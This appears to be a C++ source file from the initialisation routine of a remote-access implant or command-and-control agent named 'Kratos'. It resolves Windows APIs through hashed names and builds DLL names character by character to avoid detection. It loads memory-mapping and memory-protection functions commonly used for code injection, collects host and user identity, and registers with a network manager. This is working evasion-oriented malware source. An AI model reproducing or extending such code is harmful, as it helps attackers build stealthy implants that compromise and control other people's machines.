#include "agent/core.h"
#include "packager/packager.h"
#include "net/net.h"
#include "modules/modules.h"
#include "config/config.h"

BOOL Kratos::Init() {

	this->dlls.kernel32 = api::GetModule( HASH_STRW ( L"KERNEL32.DLL" ) );
	auto pLocalAlloc = ( decltype ( this->apis.LocalAlloc ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "LocalAlloc" ) );
	if (!pLocalAlloc)
		return FALSE;


	if ( ! this->LoadApis( ) ) {
		DEBUG_LOG("[!] Failed loading apis");
		return FALSE;
	}

	packager = new Packager();
	net      = new NetMgr();
	modules  = new Modules();

	if (!net || !packager || !modules) {
		DEBUG_LOG("[!] Failed Allocating net and/or packager/modules");
		return FALSE;
	}
	DEBUG_LOG("[+] Allocated packager,net modules");


	if( ! ParseConfig( ) ) {
		return FALSE;
	}

	if( ! this->Register( ) ) {
		DEBUG_LOG("[!] Failed register");
		return FALSE;
	}



	DEBUG_LOG("[*] Apis, Config, net init ran!");

	return TRUE;
}

BOOL Kratos::LoadApis( ) {


	this->dlls.kernel32 = api::GetModule ( HASH_STRW ( L"KERNEL32.DLL" ) );
	this->dlls.ntdll    = api::GetModule ( HASH_STRW ( L"NTDLL.DLL"    ) );





	if ( this->dlls.kernel32 ) {
		this->apis.LoadLibraryA   = ( decltype ( this->apis.LoadLibraryA   ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "LoadLibraryA"   ) );
		this->apis.GetProcAddress = ( decltype ( this->apis.GetProcAddress ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "GetProcAddress" ) );
		this->apis.CloseHandle    = ( decltype ( this->apis.CloseHandle    ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "CloseHandle"    ) );

		this->apis.LocalAlloc            = ( decltype ( this->apis.LocalAlloc			 ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "LocalAlloc"		       ) );
		this->apis.LocalFree             = ( decltype ( this->apis.LocalFree			 ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "LocalFree"			   ) );
		this->apis.LocalReAlloc          = ( decltype ( this->apis.LocalReAlloc			 ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "LocalReAlloc"		   ) );
		this->apis.GetTickCount          = ( decltype ( this->apis.GetTickCount			 ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "GetTickCount"		   ) );
		this->apis.CreateFileA           = ( decltype ( this->apis.CreateFileA			 ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "CreateFileA"		   ) );
		this->apis.MultiByteToWideChar   = ( decltype ( this->apis.MultiByteToWideChar   ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "MultiByteToWideChar"   ) );
		this->apis.GetUserDefaultGeoName = ( decltype ( this->apis.GetUserDefaultGeoName ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "GetUserDefaultGeoName" ) );
		this->apis.GetComputerNameExW    = ( decltype ( this->apis.GetComputerNameExW    ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA ( "GetComputerNameExW"    ) );
		this->apis.WaitForSingleObject   = ( decltype ( this->apis.WaitForSingleObject   ) ) api::GetProcAddress( this->dlls.kernel32, HASH_STRA( "WaitForSingleObject"    ) );
	}
	else { return FALSE; }

	#ifdef DEBUG
        CHAR buf2[ 11 ];
		buf2[ 0 ]  = 'm';
		buf2[ 1 ]  = 's';
		buf2[ 2 ]  = 'v';
		buf2[ 3 ]  = 'c';
		buf2[ 4 ]  = 'r';
		buf2[ 5 ]  = 't';
		buf2[ 6 ]  = '.';
		buf2[ 7 ]  = 'd';
		buf2[ 8 ]  = 'l';
		buf2[ 9 ]  = 'l';
		buf2[ 10 ] = '\0';
		HMODULE crt = this->apis.LoadLibraryA( buf2 );
		if( crt) {
		    this->apis.printf = ( decltype( this->apis.printf ) )api::GetProcAddress( crt, HASH_STRA( "printf" ) );
		} else { return FALSE; }

	#endif



	if (this->dlls.ntdll) {
		this->apis.RtlRandomEx               = ( decltype ( this->apis.RtlRandomEx               ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "RtlRandomEx"               ) );
		this->apis.NtOpenProcessToken        = ( decltype ( this->apis.NtOpenProcessToken        ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "NtOpenProcessToken"        ) );
		this->apis.NtQueryInformationToken   = ( decltype ( this->apis.NtQueryInformationToken   ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "NtQueryInformationToken"   ) );
		this->apis.NtQueryInformationProcess = ( decltype ( this->apis.NtQueryInformationProcess ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "NtQueryInformationProcess" ) );
		this->apis.NtCreateSection           = ( decltype ( this->apis.NtCreateSection           ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "NtCreateSection"           ) );
		this->apis.NtMapViewOfSection        = ( decltype ( this->apis.NtMapViewOfSection        ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "NtMapViewOfSection"        ) );
		this->apis.NtUnmapViewOfSection      = ( decltype ( this->apis.NtUnmapViewOfSection      ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "NtUnmapViewOfSection"      ) );
		this->apis.NtProtectVirtualMemory    = ( decltype ( this->apis.NtProtectVirtualMemory    ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "NtProtectVirtualMemory"    ) );
		this->apis.NtFlushInstructionCache   = ( decltype ( this ->apis.NtFlushInstructionCache  ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "NtFlushInstructionCache"   ) );
		this->apis.RtlExitUserProcess        = ( decltype ( this->apis.RtlExitUserProcess        ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "RtlExitUserProcess"        ) );
		this->apis.RtlExitUserThread        = ( decltype ( this->apis.RtlExitUserThread        ) )api::GetProcAddress( this->dlls.ntdll, HASH_STRA( "RtlExitUserThread"         ) );
	}
	else { return FALSE; }


	CHAR buf[ 13 ];
	buf[ 0 ]  = 'a';
	buf[ 1 ]  = 'd';
	buf[ 2 ]  = 'v';
	buf[ 3 ]  = 'a';
	buf[ 4 ]  = 'p';
	buf[ 5 ]  = 'i';
	buf[ 6 ]  = '3';
	buf[ 7 ]  = '2';
	buf[ 8 ]  = '.';
	buf[ 9 ]  = 'd';
	buf[ 10 ] = 'l';
	buf[ 11 ] = 'l';
	buf[ 12 ] = '\0';
	this->dlls.Advapi32 = this->apis.LoadLibraryA( buf );

	if ( this->dlls.Advapi32 ) {
		this->apis.GetUserNameW = ( decltype( this->apis.GetUserNameW ) ) api::GetProcAddress( this->dlls.Advapi32, HASH_STRA ( "GetUserNameW" ) );
	}
	else { return FALSE; }



	DEBUG_LOG("[+] Loaded advapi32");

	return TRUE;
}
